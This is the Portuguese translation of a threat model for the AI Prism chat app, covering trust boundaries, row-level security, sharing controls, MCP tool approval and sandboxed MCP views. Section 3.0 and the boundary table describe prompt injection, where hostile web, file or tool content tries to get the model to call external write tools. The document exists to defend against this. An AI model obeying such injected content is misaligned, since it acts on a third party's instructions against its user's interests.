<!-- i18n: source=docs/security-threat-model.md source-hash=b651bc9d95c583d292cc7e5bb90769d33b2d9566 status=current -->
# Modelo de ameaças do AI Prism

[English](../security-threat-model.md) · **Português (Brasil)** · [Español](../es/security-threat-model.md)

Este documento descreve o que o AI Prism protege, quem interage com ele, onde ficam
as fronteiras de confiança e quais ameaças têm controle hoje, com as lacunas
declaradas. Ele é uma **avaliação de engenharia do código deste repositório**, não
um parecer jurídico nem uma auditoria externa. Cada controle citado aponta para o código
que o implementa; quando algo não foi verificado, está dito.

Para as perguntas típicas de revisão de segurança, veja o
[FAQ de segurança](security-faq.md). Para reportar uma vulnerabilidade, veja o
[SECURITY.md](SECURITY.md).

- **Escopo:** o app (servidor Express em `server/`, cliente React em `client/src/`)
  e os recursos que o `databricks.yml` provisiona.
- **Fora do escopo:** a plataforma Databricks (Apps proxy, Lakebase, Unity Catalog,
  AI Gateway, SQL Warehouses serverless) e a configuração de ACLs do workspace feita
  por quem faz o deploy. Essas camadas têm controles próprios; o que o app assume delas
  está listado em [Premissas](#8-premissas-sobre-a-plataforma).

---

## 1. Ativos

| Ativo | Onde fica | Sensibilidade | Observação |
|---|---|---|---|
| Conversas e mensagens (texto, anexos, blocos, trace de tools) | Lakebase: `chat_sessions`, `chat_messages`, `chat_tool_calls` | Alta: podem conter dados da empresa e dados pessoais | Escopadas por `user_email` (ou JOIN com o dono da sessão) em todas as leituras do código atual. |
| Artefatos (decks HTML, planilhas, documentos) | Lakebase: `chat_decks`, `chat_spreadsheets`, `chat_documents` | Alta | Mesmo escopo das conversas. |
| Imagens geradas | UC Volume `ai_prism_images` (catálogo `ai_prism`) + índice `chat_images` | Média/alta | Leitura: checagem de dono no banco, depois o bytes são lidos com o token do SP (`server/imageStore.ts`). |
| Embeddings de mensagens (RAG por histórico) | Lakebase: `chat_message_embeddings` (pgvector) | Alta | Derivados do conteúdo; mesma classe de dado da mensagem. |
| Ledger de custos por chamada | Lakebase: `usage_ledger` | Média | Contém e-mail, sessão, modelo e tokens. |
| Configuração administrativa | Lakebase: `app_admins`, `model_catalog_overrides`, `app_mcp_catalog`, `app_tool_policy`, `deck_templates` | Alta (define quem é admin e quais ferramentas existem) | Escrita só por rotas com `requireAdmin`. |
| Conexões MCP do usuário | Lakebase: `user_mcp_connections` (nome, comentário, status — **sem credenciais**); a conexão em si é uma conexão do Unity Catalog, referenciada por nome | Média/alta | As credenciais ficam na conexão do UC, sob o escopo `catalog.connections`, não no Lakebase. |
| Dados do workspace lidos em nome do usuário | Unity Catalog, Genie spaces, Vector Search indexes, SQL Warehouse | Depende da fonte | Acessados via OBO: o que o usuário não pode ler, o app também não lê. |
| Credenciais de deploy e runtime | Segredos do runtime do Apps (`DATABRICKS_CLIENT_ID`/`SECRET` do SP), variáveis do operador | Crítica | Nenhum segredo no repositório (`.gitignore` ignora `.env`). `PGPASSWORD` é só para dev local. |

---

## 2. Atores

| Ator | Confiança | O que pode fazer |
|---|---|---|
| **Usuário final** (autenticado no workspace) | Autenticado pela plataforma; não confiável quanto ao conteúdo que envia | Criar conversas, usar os modelos e as ferramentas que a própria identidade alcança, editar artefatos próprios. |
| **Admin do app** (`app_admins`, por e-mail ou grupo do workspace) | Confiável para configuração | Gerenciar modelos, políticas de ferramenta, catálogo MCP e templates de deck. |
| **Owner** (`APP_OWNER_EMAIL`, quando definido) | Confiável | Mesmo que admin, mais o que `isOwner` libera (`server/authz.ts`). O bundle **não** define `APP_OWNER_EMAIL`; o admin de bootstrap é o deployer, semeado pelo job de auto-config (`bundle/auto_config.py`). |
| **Operador/deployer** | Confiável para deploy | Roda `bundle deploy`, o job de auto-config e o `apps deploy`. Vira admin de bootstrap. |
| **Administrador do workspace** | Fora do modelo do app | Controla ACLs, grupos, orçamentos e a plataforma. |
| **Atacante externo** | Sem credencial | Tenta chegar ao app sem passar pelo proxy. |
| **Usuário malicioso com conta no workspace** | Autenticado, hostil | Tenta ler dados de outro usuário (IDOR), estourar custo ou injetar instruções. |
| **Conteúdo de terceiros** | Não confiável | Descrições e respostas de servidores MCP e A2A, páginas da web (`web_search`), arquivos anexados, HTML gerado pelo modelo. |
| **Modelo de linguagem** (via AI Gateway) | Não confiável quanto à saída | Saídas podem conter instruções injetadas, HTML, SQL ou pedidos de ferramenta. |

---

## 3. Fronteiras de confiança

```mermaid
flowchart LR
  U["User in the browser"]
  subgraph PLAT["Databricks platform"]
    P["Apps proxy (OAuth/SSO)"]
    GW["AI Gateway / models"]
    UC["Unity Catalog, Genie, Vector Search, SQL Warehouse"]
    LB[("Lakebase Postgres")]
    VOL[("UC Volume for images")]
  end
  subgraph APP["App process (Express, server-dist)"]
    S["server/index.js"]
  end
  EXT["Third parties: MCP, A2A, web"]

  U -- "TB1: HTTPS + credential" --> P
  P -- "TB2: x-forwarded-email / access-token" --> S
  S -- "TB3: OBO (user token)" --> GW
  S -- "TB3: OBO" --> UC
  S -- "TB4: SP (or user, fallback)" --> LB
  S -- "TB5: SP (or user, fallback)" --> VOL
  S -- "TB6: untrusted content" --> EXT
  GW -. "TB7: untrusted model output" .-> S
  S -- "TB8: slide HTML in iframe" --> U
```

| Fronteira | Quem cruza | Garantia que o app depende | Onde a verificação acontece |
|---|---|---|---|
| **TB1** Usuário → Apps proxy | Navegador/cliente | Autenticação OAuth/SSO do workspace | Plataforma |
| **TB2** Proxy → processo do app | Cabeçalhos `x-forwarded-email` e `x-forwarded-access-token` | O proxy sobrescreve esses cabeçalhos a partir da sessão autenticada | Plataforma; o app exige os dois e **confere o vínculo** e-mail ↔ token no workspace (`server/identityBinding.ts`, SCIM `/Me`, cache de 5 min por hash do token). Sem resposta do workspace, aceita e registra aviso |
| **TB3** App → APIs do workspace | Token OBO do usuário | As permissões do próprio usuário (UC, Genie, endpoints) | Plataforma, com os escopos declarados em `databricks.yml` (`user_api_scopes`) |
| **TB4** App → Lakebase | Service principal do app por padrão (um papel Postgres para todos os usuários; não é dono das tabelas, sem `BYPASSRLS`). Como fallback, o próprio papel Postgres do chamador com o token OBO (`createWithClient`, `server/db/pool.ts`; veja a §4 e a G15) | No caminho do SP do app: **RLS com `FORCE`** nas tabelas do app (migração 0003), exceto `schema_migrations` (sem RLS, `server/db/rls.ts`) e `project_members` (`ENABLE` sem `FORCE`, migração 0005); a identidade do usuário vai por transação (`withTx`: `app.user_email`, `app.user_groups`, `app.is_admin`) | Banco (G2 fechada; o fallback é a G15, mitigada) |
| **TB5** App → Volume | SP do app (`all-apis`), ou o token do usuário quando o token do SP não está disponível (exige o escopo `files`) | O Volume não tem ACL por usuário: uma imagem só é alcançada pela sua linha em `chat_images`, que a RLS limita ao dono (TB4) | App + banco |
| **TB6** App → terceiros | Respostas de MCP/A2A/web; consultas de busca enviadas ao provedor (via Unity Gateway com o token do usuário, ou API com chave) | Nenhuma: conteúdo é tratado como dado, não como instrução | Parcial (G7 mitigada; G12 mitigada para `web_search`; G14) |
| **TB7** Modelo → app | Texto, HTML e pedidos de ferramenta | Renderização segura no cliente; ferramentas rodam com o OBO do usuário | Parcial |
| **TB8** App → iframe do slide | HTML/CSS gerado pelo modelo | Sandbox do iframe; `<script>` removido do HTML persistido | `client/src/components/deck/HtmlSlideFrame.tsx`, `server/domains/chat/blocks.ts` (`sanitizeHtmlDeck`) |
| **TB9** Usuário → outro usuário (compartilhamento, W2-3) | Membros de um projeto: conversas, mensagens, instruções e arquivos do projeto | Só membros atuais (pessoa ou grupo SCIM confirmado) leem e postam; papel owner > manage > view; admin do app **sem** acesso implícito; quem sai perde tudo, inclusive as conversas que criou | Banco: a partir da migração 0008, a participação é `ai_prism.aip_my_project_ids()` (avaliada uma vez por statement; ADR 0016) e `ai_prism.aip_project_rank` dá o nível do papel; antes da 0008, `aip_project_rank` decide as duas coisas; políticas `aipj_*` (migração 0005, incluindo uma política **restritiva** em `chat_sessions`); app: `server/access.ts`, `server/db/projects.ts`, `sessionAccessSql` (`server/ownerScopedWrites.ts`) |
| **TB10** Usuário → destinatário nomeado (compartilhamento por cópia ou ao vivo, SH5) | Uma conversa ou um artefato compartilhado com pessoas nomeadas: respostas, tabelas, gráficos e artefatos, que podem conter dados que o destinatário não poderia consultar sozinho | Só leem as pessoas ou os grupos SCIM confirmados que quem compartilha nomeou, e só enquanto o compartilhamento valer; a cópia (snapshot) é congelada e sempre somente leitura; quem compartilha confirma as fontes de dados antes de ele existir; os resultados brutos das ferramentas não saem; admin do app **sem** acesso implícito; só o dono apaga | Banco: tabelas `shares` e `share_recipients` (migração 0027), políticas `aips_*`, as funções de conjunto `aip_my_share_ids` / `aip_share_rank` / `aip_my_live_*` (ADR 0016), o gatilho `aips_recipient_role_guard` e a política restritiva `aips_owner_delete_gate`; app: `server/shareAccess.ts`, `server/shareSnapshot.ts`, `server/db/shares.ts`, `server/routes/shares.ts` |

**TB9 em detalhe.** Até a W2-3 todo dado tinha um dono e nenhuma linha era lida
por outra pessoa. Projetos abrem a primeira fronteira entre usuários:

- *Quem é membro* é decidido no banco, a partir de
  `app.user_email` e de `app.user_groups` (JSON com os grupos SCIM do chamador, que
  `withTx` define a cada transação). Identidade vazia nunca casa, com ou sem grupos;
  `app.is_admin` não é lido por nenhuma política de projeto. A função de decisão depende do nível da migração: a partir da migração 0008, a participação é `aip_my_project_ids()`, avaliada uma vez por statement (ADR 0016), e `aip_project_rank(projeto)` só dá o nível do papel (owner, manage, view); antes da 0008, `aip_project_rank(projeto)` decide as duas coisas, uma vez por sessão de projeto.
- *Grupos falham fechado*: `server/access.ts` consulta SCIM `/Me` com o token do
  usuário (timeout de 3 s, cache de 5 min; falha em cache por 30 s). Só um HTTP 200
  completo conta: 206 (Partial Content), outro 2xx, lista paginada (`totalResults`
  maior que a lista, `itemsPerPage` menor, `startIndex` > 1), entrada malformada,
  erro HTTP, de rede, timeout ou corpo inesperado = nenhum grupo, e um grupo nunca concede o que
  não pôde ser provado. Só os grupos que `/Me` devolve contam (sem expansão de
  grupos aninhados). Usuário e grupo são `kind`s diferentes: um grupo com o nome
  do e-mail de alguém não dá acesso a essa pessoa.
- *Conversa de projeto*: a política restritiva `aipj_project_gate` faz `AND` com a
  de dono da 0003, então nem o criador lê uma conversa de projeto depois de sair. As
  tabelas filhas (mensagens, ferramentas, compactações, Genie, embeddings) checam a
  sessão por subconsulta em `chat_sessions`, que passa pelo mesmo filtro. Membros
  postam (inclusive viewers); a linha de custo e os artefatos de quem postou ficam
  no nome de quem postou. A partir da migração 0012, as apresentações, planilhas,
  documentos e imagens de uma conversa de projeto também são *legíveis* pelos
  membros atuais (`aipj_member_read`, só `FOR SELECT`, participação como conjunto
  conforme a ADR 0016); só quem os criou os escreve, e o app responde 403
  `artifact_read_only` ao salvar ou editar com IA de outro membro (os getters
  devolvem `read_only`). Quem sai do projeto, ou um admin do app que não é membro,
  não lê nenhum deles (404), o criador inclusive: os getters do app exigem participação atual para artefatos de um chat de projeto (a política `aip_owner` da 0003 ainda deixa o banco devolver ao criador a própria linha, então essa regra vive no app, `artifactReadSql` em `server/db.ts`). As imagens de um chat de projeto saem com `private, no-cache` e ETag (o servidor decide a cada exibição, 304 se não mudou), então o navegador não guarda cópia depois que o acesso é revogado. Excluir um projeto apaga do volume os arquivos de
  imagem dos chats dele depois do commit (best-effort, 4 por vez; as falhas são
  contadas em um único aviso). Um gatilho impede trocar `user_email` de uma sessão e só
  deixa tirar uma conversa do projeto com manage+ (e só o criador, porque a linha
  precisa continuar visível para quem escreve).
- *Reescrever a história de uma conversa de projeto* (editar um prompt, regenerar
  uma resposta, trocar a variante ativa, responder às perguntas de uma mensagem,
  compactar) exige manage ou owner: view lê e posta turnos novos (`/api/chat`,
  `/continue`), mas não muda o que outro membro escreveu. A regra é por papel e não por
  autoria (o autor de cada mensagem, `chat_messages.sent_by`, é carimbado por um trigger do banco a partir da
  identidade da transação, então o cliente não consegue defini-lo, mas ele serve para exibição, não para acesso); a rota responde 403
  (`historyRewriteAccess`, `server/db/projects.ts`) e o SQL da escrita repete a regra
  (`historyWriteSql`, `server/ownerScopedWrites.ts`). Conversas pessoais: só o dono.
- *Sem exceção para a identidade de manutenção* (AC-P1): a varredura de retenção
  (0007: e-mail vazio + a flag da varredura) não lê nem apaga nada de uma conversa de
  projeto, porque a política restritiva não tem cláusula para ela. Conversas de
  projeto ficam fora da retenção por idade (saem com o projeto, `ON DELETE CASCADE`);
  uma retenção própria de projeto é acompanhamento.
- *Por que `project_members` não tem `FORCE`*: uma política em `project_members`
  que lê `project_members` (para mostrar o elenco aos membros) entraria em recursão.
  A função de pertinência é `SECURITY DEFINER`, com `search_path` fixo, do dono da
  tabela (`ai_prism_owner`), que lê a tabela sem políticas; o papel do app continua
  preso a elas. Durante a janela de hand-off do deploy (o SP é membro temporário do
  dono, `server/db/grants.ts`) o SP também passaria por cima nessa tabela, como já
  pode fazer `ALTER TABLE` em qualquer uma: a janela fecha no `migrate.mjs grants`.
- *Contexto do projeto no turno* (N1a, ADR 0013): as instruções e os arquivos do projeto da conversa
  são lidos no turno como quem chama (`server/projectContext.ts` via `withTx`, então as políticas acima
  valem): um membro, direto ou por grupo, os recebe; quem não é membro e o admin do app não recebem nada, e
  uma consulta de grupos que falha não concede nada. O texto dos arquivos é emoldurado como dado
  (`<project_file>`) e não consegue fechar a moldura; as instruções vêm só de membros manage+. A leitura tem
  limite de tempo (1,5 s) e o texto dos arquivos é limitado por `PROJECT_CONTEXT_FILES_MAX_TOKENS`.
- *Arquivos de projeto* guardam só o texto extraído (sem bytes, sem caminho de
  armazenamento): o nome é reduzido ao último segmento, sem `/`, `\` ou controle.
- *Apagar um artefato (migração 0026).* O dono de uma apresentação, planilha, documento ou imagem é quem criou o chat de origem, seja quem for o autor. O banco impõe isso: uma política `DELETE` restritiva (`aips_owner_delete_gate`) nas quatro tabelas de artefatos se soma (AND) a todas as permissivas, então nem SQL com o papel do app apaga o artefato de um chat alheio (o apagar do próprio chat e a varredura de retenção passam pela chave estrangeira em cascata, que as políticas não interceptam). Cada exclusão por `DELETE /api/artifacts/:kind/:id` grava uma linha `artifact.delete` em `admin_audit` a partir de um trigger `AFTER DELETE` (`SECURITY DEFINER`, `search_path` fixo), na mesma transação: a linha só existe para uma exclusão que aconteceu, o papel do app não consegue inserir uma sozinho, e ela leva só o tipo e o id do artefato. O *ator* da auditoria é sempre derivado pelo trigger de `app.user_email` (a identidade que as políticas de linha usam), com o esquema sem chave (12 primeiros hex do sha256 do e-mail em minúsculas); nenhum valor enviado pelo chamador chega a `actor_hash`. O hash com chave (`h2:`) que o app usa em outros pontos não pode ser calculado no banco (a chave é um segredo do app que não deve viajar numa configuração), e um valor com chave vindo do chamador poderia ser o de outra pessoa, reaproveitado depois de lido pela política de leitura de admin, então este evento usa a forma sem chave. O ator tem, portanto, exatamente a fronteira de confiança de `app.user_email`: ambos são definidos pelo app no papel compartilhado, e quem consegue defini-los já age como esse usuário.
- *Desclassificação de dados obtidos com o token de outro membro, e o endurecimento D84* (migração 0020). Um projeto é uma concessão ao vivo: o membro lê tudo nas conversas do projeto, incluindo as respostas, tabelas e gráficos feitos com dados que outro membro buscou com o próprio token. O Unity Catalog audita só a consulta da primeira pessoa, então adicionar um membro desclassifica esses dados para ele. Nenhum mecanismo impede isso e ainda permite compartilhar; os controles são consentimento, minimização, escopo, rastreabilidade e uma chave geral:
  - *Consentimento*: mover uma conversa para um projeto antes lista as fontes de dados que ela contém (`GET /api/shares/preview`, só tipos, nomes e contagens, nunca linhas ou resultados, e só para o criador da conversa) e recusa com 409 `acknowledgment_required` a menos que a requisição traga `acknowledge: true` quando alguma fonte foi obtida com o token de quem chama.
  - *Minimização*: o payload bruto de uma chamada de ferramenta (`arguments` e `result`) só é devolvido para os turnos que o próprio usuário enviou (`chat_messages.sent_by`; uma linha sem autor é do criador da conversa). É no app de propósito, porque a RLS não consegue esconder uma coluna e o app é o único leitor. A mesma regra vale para mais três caminhos: a View e o contexto do MCP Apps (`GET /api/mcp-apps/view/:id`, `/context` e `POST /tools/call` respondem 403 `payload_author_only` para quem não é o autor, porque o HTML guardado da View pode embutir o resultado), o recap de ferramentas reenviado ao modelo (sempre emitido, qualquer que seja o `TOOL_RECAP`: "executado por outro participante desta conversa") e a **compactação**: numa conversa de projeto, ou com mais de um autor, a entrada do resumo lista cada chamada mas retém seus argumentos e resultado, porque um resumo é guardado uma vez e reenviado nos turnos seguintes de todos os participantes. Um resumo feito quando a conversa ainda era pessoal leva os resultados brutos do dono, então cada resumo guardado tem `chat_compactions.payload_free` (falso em toda linha escrita antes da 0020): numa conversa de projeto só os resumos sem payload são lidos, como divisor ou num replay, e um resumo antigo nunca é incorporado a um novo. Ele continua guardado (desanexar de volta para pessoal o mostra de novo) e a próxima compactação refaz o contexto sem payload. A política do admin `sharing.sharedToolPayloads = 'all'` suspende a regra em todos eles. A divulgação antes da mudança conta todas as variantes de uma resposta (o carrossel de versões envia cada uma), não só a ativa.
  - *Escopo*: a conversa Genie é chaveada por (sessão, space, usuário) (`chat_genie_conversations.user_email`, índice único `chat_genie_conversations_user_key`), então o turno de um membro nunca continua a conversa Genie de outro com o próprio token. Uma linha anterior à migração é do criador da conversa. O principal de um membro é resolvido pelo SCIM com o token de quem chama (`server/principal.ts`): desconhecido = 400 `invalid_recipient`, queda do SCIM = 503 `scim_unavailable` (falha fechada) e um token que não pode filtrar o SCIM é repetido com o service principal do app (uma consulta exata que só prova a existência e não concede nada) e só quando nenhum dos dois pode filtrar o principal é aceito como `unverified` (registrado uma vez por processo). O nome é enviado como digitado e comparado sem diferenciar maiúsculas.
  - *Rastreabilidade*: adicionar, alterar e remover um membro e anexar ou desanexar uma conversa gravam linhas `project.*` em `admin_audit` (alvo `project:<id>`, o autor com hash, um usuário como hash e um grupo pelo nome; nunca e-mail ou conteúdo), na própria transação da mutação, pela política `aipa_project_audit_insert` (só essas cinco ações, só um alvo estrito `project:<id>` de um projeto de que quem chama é membro agora, `details` de no máximo 2 KB; a saída de um membro é registrada logo antes de a linha ser apagada).
  - *Chave geral*: `app_settings['sharing'].projects = 'off'` recusa um novo membro e a mudança para um projeto com 403 `sharing_disabled`; quem já está no projeto mantém o acesso.
  - Resíduos: o `actor_hash` não pode ser conferido pelo banco (é um HMAC com chave do app; o app é o único escritor), então um membro ainda poderia gravar uma linha para o próprio projeto com um autor inventado; a leitura da trilha de auditoria pelo admin não muda; o fallback `unverified` aceita um principal desconhecido quando o workspace não deixa quem chama filtrar o SCIM; o lock de turno em processo não muda.
- Provas: `server/isolation.projects.test.js` (SQL cru como o papel do app, sem
  código do app) e a matriz de permissões em `tests/routes/projects.test.mjs`.

**TB10 em detalhe.** Um compartilhamento abre uma segunda fronteira entre usuários, além dos projetos: uma pessoa lê o que outra buscou com o próprio token, sem ser membro de nada. Há dois modos no banco (migrações 0027 e 0030): a cópia (snapshot) e o compartilhamento ao vivo, que só é alcançável quando um admin liga `sharing.live`. No modo ao vivo cada rank (view, edit, manage) é imposto pelo banco (as políticas por rank, a lista de colunas do `aipj_session_guard`, `sharing.maxRole`) e de novo por cada rota (`server/routeClassification.ts` as lista); o turno, as ferramentas e as edições com IA de quem recebe rodam com o token dela e caem nas linhas de custo dela, e os resultados brutos das ferramentas dos turnos de outras pessoas continuam só do autor.

- *Desclassificação.* Um snapshot leva as respostas, tabelas, gráficos e artefatos de uma conversa. O Unity Catalog audita só a consulta de quem compartilha, então compartilhar desclassifica esses dados para cada destinatário. Nenhum mecanismo impede isso e ainda permite compartilhar; os controles são consentimento, minimização, escopo, rastreabilidade e uma chave geral.
- *Consentimento.* `GET /api/shares/preview` lista as fontes de dados (tipo, nome e contagem, nunca linhas), cada uma com uma chave `tipo:rótulo`. `POST /api/shares` exige que `acknowledgedSources` seja exatamente essas chaves, ou responde 400 `sources_changed` com a lista atual.
- *Minimização.* O snapshot (`v: 1`, `server/shareSnapshot.ts`) guarda a variante ativa de cada resposta e nunca o raciocínio, as outras variantes, os candidatos de gráfico, os internos da compactação, o texto dos anexos, a contagem de linhas e os links do workspace de uma fonte, nem o caminho de armazenamento de uma imagem. Uma chamada de ferramenta guarda nome, rótulo, status e duração; seus `arguments` e `result` brutos ficam nulos, a menos que quem compartilha tenha optado E a política do admin seja `sharing.toolPayloads = 'owner_choice'` E a chamada seja de um turno que ela mesma enviou (o "só o autor" vale também para uma conversa de projeto que ela copia). Uma imagem é servida por id, só se o snapshot a lista, do caminho que o snapshot registrou (`GET /api/shares/:token/images/:imageId`, `private, no-cache`, nunca um caminho vindo do cliente).
- *Escopo.* O token tem 128 bits aleatórios (22 caracteres base64url) e não basta sozinho: quem chama também precisa ser um destinatário nomeado (um usuário, ou um grupo SCIM que está nos grupos dela: falha fechada, como no TB9). Toda forma de não conseguir ler um compartilhamento (token malformado, inexistente, expirado, revogado, não destinatário, modo ou tipo desligado) é o mesmo corpo 404. Um snapshot é lido só da linha de `shares`, então as tabelas da fonte não precisam de política para ele e o destinatário não lê mais nada da conversa. A lista de destinatários é visível a eles.
- *Snapshot é só leitura (D87), no banco.* O gatilho `aips_recipient_role_guard` recusa qualquer papel de destinatário que não seja `view` num snapshot, inclusive para o dono e o superusuário; só o dono adiciona ou remove destinatários de um snapshot (as políticas e `canGrant` em `server/shareAccess.ts`). "Fazer minha cópia" (`POST /api/shares/:token/fork`, posto 1, `sharing.allowCopy`) cria uma conversa nova de que o destinatário é dono, com cópia própria dos artefatos e das imagens, sem payload de ferramenta e com o token dela daí em diante; o compartilhamento não muda.
- *O modo ao vivo fica desligado até um admin ligá-lo.* Toda função ao vivo devolve zero linhas enquanto `app_settings['sharing'].live` não for `on` (o padrão é desligado), e `POST /api/shares` recusa `mode: 'live'` com 403 `sharing_disabled` até lá. Ligado, os papéis são impostos duas vezes: pelo banco (migração 0030: as políticas por rank, a lista de colunas do `aipj_session_guard`, `sharing.maxRole` dentro das funções de rank) e por cada rota (`server/routeClassification.ts`; o turno é admitido antes de o stream abrir). O ao vivo traz exposição contínua (o que for consultado daí em diante também fica visível), a regra "só o autor" do payload em todos os caminhos e o lock de turno só em memória (várias instâncias podem intercalar dois turnos: os dois gravam, em ordem, nada se perde). Uma conversa com compartilhamento ao vivo válido não pode ser movida para um projeto, e um compartilhamento ao vivo de conversa de projeto é recusado (409 `live_shared` e 409 `use_project_membership`); os dois são decididos no banco sob um lock na linha da conversa, então um anexar e um compartilhar simultâneos terminam com exatamente um modelo de acesso (`aipj_project_gate` continua restritiva). Um snapshot de conversa de projeto exige manage ou owner no projeto.
- *Dono e exclusão.* Só o dono revoga (`DELETE /api/shares/:token`, idempotente), muda a validade (horas ou dias, até `sharing.maxExpiryDays`; «nunca» grava `expires_at` NULL e só existe enquanto `sharing.allowNeverExpire` estiver ligado, o padrão) ou apaga a fonte. A política restritiva `aips_owner_delete_gate` (migração 0026, que a 0027 reaproveita e cujo `down` deixa no lugar) deixa só o dono da conversa apagar um artefato, inclusive quando o criador não é o dono; a linha `artifact.delete` da auditoria é gravada pelo gatilho da 0026, que convive com o gatilho de limpeza dos compartilhamentos da 0027. Apagar a conversa apaga todos os compartilhamentos dela (`ON DELETE CASCADE`), apagar um artefato apaga os compartilhamentos que apontam para ele (um gatilho), e as cópias que os destinatários fizeram continuam deles. A linha de um compartilhamento fica 7 dias após expirar ou ser revogada e então é apagada pela varredura de retenção (`runShareSweep`).
- *Chave geral.* As chaves `snapshot`, `live`, `chats` e `artifacts` de `app_settings['sharing']` são lidas pelo banco a cada comando (`aip_share_valid`): um compartilhamento cujo modo ou tipo está desligado fica invisível aos destinatários na hora, e um valor inválido lê como o padrão, nunca como "ligado". As linhas ficam, então religar restaura.
- *Rastreabilidade.* `share.create`, `share.recipient_add|recipient_role|recipient_remove`, `share.leave`, `share.expiry_change`, `share.revoke` e `share.fork` gravam em `admin_audit` na própria transação da mudança, `share.view` uma vez por destinatário, compartilhamento e dia, e `share.denied` com limite (5 por pessoa a cada 10 minutos); alvo `share:<id>`, os detalhes são só contagens, tipos e motivos, pela política `aipa_share_audit_insert` (só essas ações, um compartilhamento de quem grava, detalhes de até 2 KB).
- Resíduos: um destinatário pode copiar, exportar ou fotografar o que consegue ler (`sharing.allowCopy` só remove a ação de cópia do próprio app); o cache de grupos mantém por até 5 minutos quem saiu de um grupo SCIM; o fallback `unverified` da validação de principal (TB9) vale também para destinatários; a deduplicação e o limite de `share.view` e `share.denied` são por processo (várias instâncias podem gravar uma visualização mais de uma vez); o `actor_hash` não pode ser conferido pelo banco (como no TB9); um admin do app ainda não revoga o compartilhamento de outra pessoa (o card de admin chega com a interface de compartilhamento). `shares` e `share_recipients` não têm `FORCE` pelo mesmo motivo de `project_members`.
- Provas: `server/isolation.shares.test.js` (SQL cru como o papel do app: os dois modos, cada tabela, cada papel), `tests/routes/shares.test.mjs` (cada rota e código de erro), `server/shares.migration.test.ts` (up, down, up).

---

### 3.0 Chamadas MCP de escrita precisam da aprovação do usuário; uma chamada interrompida nunca é silenciosa (C-06, C-07)

Conteúdo hostil (uma página, um documento, o resultado de uma tool) pode induzir o modelo a chamar uma tool MCP externa capaz de escrever. O controle não depende do modelo nem de qualquer texto que ele leia.

- **Classe.** `server/domains/mcp/mcpToolClass.ts`: uma tool é `read` apenas se suas anotações MCP dizem `readOnlyHint: true` e não dizem `destructiveHint: true`. Todo o resto, inclusive uma tool sem anotações, é `write`. Um admin pode definir `read` ou `write` por tool no catálogo MCP (`PUT /api/admin/mcp-catalog/:name/tool-classes/:tool`, guardado em `app_mcp_catalog.tool_classes`, auditado como `mcp_catalog.tool_class` em `admin_audit`); a sobrescrita vale mais que as anotações. O catálogo fica em cache por processo por 30 segundos, então uma mudança chega a todas as instâncias nesse prazo.
- **Aprovação.** `server/domains/chat/modelToolLoop.ts` pausa uma chamada `write` e emite o evento `tool_approval` (`shared/contracts/turnEvents.ts`) com a tool, o servidor, os argumentos como texto truncado e um nonce de uso único. O usuário responde com `POST /api/tool-approvals/:id/decision` (`shared/contracts/toolApprovals.ts`): autenticada, coberta pelo guarda de CSRF, restrita ao dono em SQL (row-level security mais `owner_email`), e o nonce vale uma vez (só o sha256 é guardado, em `mcp_tool_approvals`, migração 0062). Outro usuário, um nonce errado ou reutilizado, uma aprovação expirada ou já decidida dão o mesmo 404. Negar e o timeout (`MCP_APPROVAL_TIMEOUT_MS`, padrão 2 minutos, de 5 segundos a 15 minutos) devolvem um erro de tool que o modelo vê; a aprovação é por chamada, sem "sempre permitir". O registro fica no Postgres, então a resposta pode chegar a qualquer instância.
- **Execuções sem ninguém presente.** Um turno agendado ou outro turno headless não tem usuário: uma chamada MCP `write` é recusada com `mcp_write_headless`. Os fluxos de agentes do Studio mantêm o próprio nó de aprovação e não são perguntados duas vezes.
- **Interrupção (C-07).** O `AbortSignal` do turno entra no transporte MCP (`server/domains/mcp/mcpClient.ts`, `callMcpTool` com sinal; o SDK envia `notifications/cancelled`). Uma chamada `write` que foi enviada e depois interrompida, ou que expirou (`MCP_CALL_TIMEOUT_MS`, padrão 60 segundos), não pode ser dada como falha: ela é registrada com status `uncertain`, um aviso `mcp_call_uncertain` é exibido e salvo com a resposta, e o modelo é instruído a não repeti-la às cegas. Uma chamada interrompida antes de ser enviada (por exemplo, esperando a aprovação) nunca chega ao remoto.

Risco residual: o usuário pode aprovar uma chamada sem ler, e um servidor MCP que mente nas anotações (ou uma tool de leitura com efeitos colaterais) é considerado confiável até um admin sobrescrever. O cancelamento por HTTP é de melhor esforço, e por isso o resultado é exibido em vez de presumido.

### 3.1 MCP Apps: uma View é código não confiável (TB9)

Quando uma tool MCP declara um recurso de interface e um administrador ligou o MCP Apps, o chat pode mostrar a View em HTML dessa tool. Quem a escreve é quem opera o servidor MCP, então a View é um script não confiável rodando no navegador do usuário, a um clique da sessão autenticada. Projeto e limites: [`docs/pt-BR/mcp-apps.md`](mcp-apps.md), [ADR-0019](../adr/0019-mcp-apps-host.md).

| Ameaça | Controle |
|---|---|
| A View lê a página, os cookies ou a API do app | `<iframe sandbox="allow-scripts allow-forms">` (sem `allow-same-origin`): uma origem opaca. O documento é servido por `GET /api/mcp-apps/view/:id` com uma **CSP no cabeçalho** que começa com `sandbox allow-scripts allow-forms`, então é opaco mesmo se aberto sozinho; só um iframe pode carregá-lo (`Sec-Fetch-Dest: iframe`, senão 400) |
| A View envia dados para fora | A CSP é `default-src 'none'` mais as origens que o servidor declarou, filtradas (só `https`, no máximo 32 por diretiva, nunca o host do app, o host do workspace nem um host Databricks, sem `'self'`, sem `'unsafe-eval'`). O espaço reservado lista os domínios antes de o usuário abrir, e a CSP vai para o log quando um App é capturado. Um domínio declarado é de confiança do administrador que publica o serviço e liga a funcionalidade |
| Um `postMessage` forjado | A ponte só aceita uma mensagem quando `event.source` é a janela da própria View (`PostMessageTransport(win, win)`), nunca por texto de origem |
| A View imita a interface do app ou pede credenciais | Borda e rótulo fora do quadro; `form-action` limitado às origens declaradas; sem popups e sem navegação do topo |
| A View faz o app agir | As chamadas de tool dela passam pela mesma admissão de uma chamada do modelo (classe de credencial, política de tools da organização, serviço oculto, o token de **quem pediu**), só para tools visíveis ao app do mesmo serviço, com uma confirmação que mostra os argumentos completos (acima de 16 KiB: recusado), tempo limite de 20 s, resultado de 1 MiB, 60 chamadas por minuto por usuário. `ui/message` só preenche o compositor; um link só abre depois de uma confirmação, só https |
| Outro usuário abre a View | A linha é legível pelo dono do chat e, em um chat de projeto, pelos membros do projeto (segurança por linha, a mesma regra do chat); qualquer outro recebe o mesmo 404 de um id inexistente. A resposta de sessões nunca carrega o HTML |
| Um recurso enorme ou lixo | MIME exato, 1 MiB, 4 Apps por resposta, 3 Views por página, um CHECK no banco sobre o tamanho guardado; uma falha mantém o resultado simples da tool |
